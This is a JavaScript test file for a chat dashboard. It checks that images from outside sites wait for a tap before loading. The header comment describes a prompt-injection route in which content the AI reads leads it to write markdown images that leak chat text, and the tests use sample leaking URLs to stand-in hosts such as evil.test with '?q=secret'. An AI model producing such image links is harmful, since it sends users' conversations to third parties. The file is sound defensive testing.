/* A picture from an outside site waits for one tap before it loads.

       node tests/js/test_outside_images.js

   A picture loads the moment it is drawn. A web page, an email or a customer message the AI read
   could lead it to write ![x](https://site/?q=<words of the chat>), and the browser would send
   those words to that site without anyone pressing anything. Now only pictures from the brain,
   this server, data: and blob: load at once; another site waits for a tap, which trusts the
   site on this device. An address with a lot of data in it asks every time. */
const store = {};
globalThis.localStorage = {
  getItem: (key) => (key in store ? store[key] : null),
  setItem: (key, value) => {
    store[key] = String(value);
  },
};
const fs = require('fs');
const path = require('path');
const render = require('../../dashboard/chat-render.js');
const { mdToHtml, outsideImageHost, imageCarriesData, showWaitingImage } = render;

const failed = [];
function check(label, passed, detail) {
  console.log(
    (passed ? 'ok   ' : 'FAIL ') + label + (!passed && detail ? '  [' + detail + ']' : ''),
  );
  if (!passed) failed.push(label);
}
const KEY = 'naota.image_hosts_ok';
const longQuery = '?d=' + 'a'.repeat(120);

// ---------- 1. what counts as outside ----------
check(
  'https address is outside',
  outsideImageHost('https://Pics.Example.org/a.png') === 'pics.example.org',
);
check(
  'address without scheme (//host) is outside',
  outsideImageHost('//evil.test/a.png') === 'evil.test',
);
check('brain path is not outside', outsideImageHost('attachments/a.png') === '');
check('server path is not outside', outsideImageHost('/files/raw?path=a.png') === '');
check('data: is not outside', outsideImageHost('data:image/png;base64,AAAA') === '');
check('short query carries no data', !imageCarriesData('https://x.test/a.png?w=300'));
check('long query carries data', imageCarriesData('https://x.test/a.png' + longQuery));
check('long fragment carries data', imageCarriesData('https://x.test/a.png#' + 'b'.repeat(120)));

// ---------- 2. drawing ----------
const waiting = mdToHtml('![tracker](https://evil.test/p.png?q=secret)');
check('untrusted site waits as a button', /class="nt-img-wait"/.test(waiting), waiting);
check('untrusted site draws no <img>', !/<img/.test(waiting), waiting);
check('button names the site', waiting.includes('evil.test'), waiting);
check('no scheme waits too', /nt-img-wait/.test(mdToHtml('![x](//evil.test/p.png)')));
const local = mdToHtml('![x](attachments/a.png)');
check(
  'brain picture shows at once',
  /<img class="tro-anh"/.test(local) && !/nt-img-wait/.test(local),
);
check('brain picture keeps the referrer as before', !/referrerpolicy/.test(local));
const editor = mdToHtml('![x](https://evil.test/p.png)', 'brain', { trinhSua: true });
check('the .md editor keeps drawing <img> so saving keeps ![](...)', /<img/.test(editor), editor);

store[KEY] = JSON.stringify(['ok.test']);
const trusted = mdToHtml('![x](https://ok.test/p.png)');
check('trusted site shows at once', /<img class="tro-anh"/.test(trusted), trusted);
check('outside picture sends no referrer', /referrerpolicy="no-referrer"/.test(trusted), trusted);
const heavy = mdToHtml('![x](https://ok.test/p.png' + longQuery + ')');
check('trusted site with data in the address still waits', /nt-img-wait/.test(heavy), heavy);
check('that button is marked heavy', /data-img-heavy="1"/.test(heavy), heavy);
store[KEY] = 'not json';
check(
  'broken stored list counts as empty',
  /nt-img-wait/.test(mdToHtml('![x](https://ok.test/p.png)')),
);

// ---------- 3. the tap ----------
function fakeButton(attrs) {
  const button = {
    attrs,
    replacedWith: null,
    getAttribute: (name) => (name in attrs ? attrs[name] : null),
    closest: () => button,
    replaceWith: (...nodes) => {
      button.replacedWith = nodes;
    },
  };
  return button;
}
function tap(button, others) {
  globalThis.document = {
    querySelectorAll: () => others,
    createElement: () => {
      const holder = { childNodes: [] };
      Object.defineProperty(holder, 'innerHTML', {
        set: (html) => holder.childNodes.push(html),
      });
      return holder;
    },
  };
  let stopped = false;
  const handled = showWaitingImage({
    target: button,
    preventDefault() {},
    stopPropagation() {
      stopped = true;
    },
  });
  delete globalThis.document;
  return handled && stopped;
}
store[KEY] = '[]';
const first = fakeButton({
  'data-img-src': 'https://pics.test/a.png',
  'data-img-alt': 'a',
  'data-img-host': 'pics.test',
});
const sibling = fakeButton({
  'data-img-src': 'https://pics.test/b.png',
  'data-img-alt': 'b',
  'data-img-host': 'pics.test',
});
const stranger = fakeButton({
  'data-img-src': 'https://else.test/c.png',
  'data-img-alt': 'c',
  'data-img-host': 'else.test',
});
check('tap is handled and goes no further', tap(first, [first, sibling, stranger]));
const shown = String(first.replacedWith && first.replacedWith[0]);
check(
  'tap draws the real picture',
  /<img class="tro-anh" src="https:\/\/pics\.test\/a\.png"/.test(shown),
  shown,
);
check('tap remembers the site', JSON.parse(store[KEY]).includes('pics.test'), store[KEY]);
check('other pictures of that site show too', !!sibling.replacedWith);
check('pictures of another site keep waiting', !stranger.replacedWith);
const heavyButton = fakeButton({
  'data-img-src': 'https://spy.test/a.png' + longQuery,
  'data-img-host': 'spy.test',
  'data-img-heavy': '1',
});
tap(heavyButton, []);
check('heavy address shows once', !!heavyButton.replacedWith);
check('heavy address is not remembered', !JSON.parse(store[KEY]).includes('spy.test'), store[KEY]);
store[KEY] = JSON.stringify(Array.from({ length: 250 }, (_v, i) => 'h' + i + '.test'));
tap(fakeButton({ 'data-img-src': 'https://new.test/a.png', 'data-img-host': 'new.test' }), []);
const kept = JSON.parse(store[KEY]);
check(
  'the list keeps at most 200 sites, newest kept',
  kept.length === 200 && kept.at(-1) === 'new.test',
);

// ---------- 4. words on screen ----------
const dashboard = path.join(__dirname, '..', '..', 'dashboard');
for (const lang of ['vi', 'en']) {
  const words = JSON.parse(fs.readFileSync(path.join(dashboard, 'i18n', lang + '.json'), 'utf8'));
  for (const key of ['crender.img_outside', 'crender.img_outside_data'])
    check(lang + ' has ' + key + ' with {host}', String(words[key] || '').includes('{host}'));
}
const css = fs.readFileSync(path.join(dashboard, 'style.css'), 'utf8');
check('style.css draws the waiting button', /\.nt-img-wait\s*\{/.test(css));

if (failed.length) {
  console.log('FAIL - test_outside_images: ' + failed.length);
  process.exit(1);
}
console.log('OK - test_outside_images');
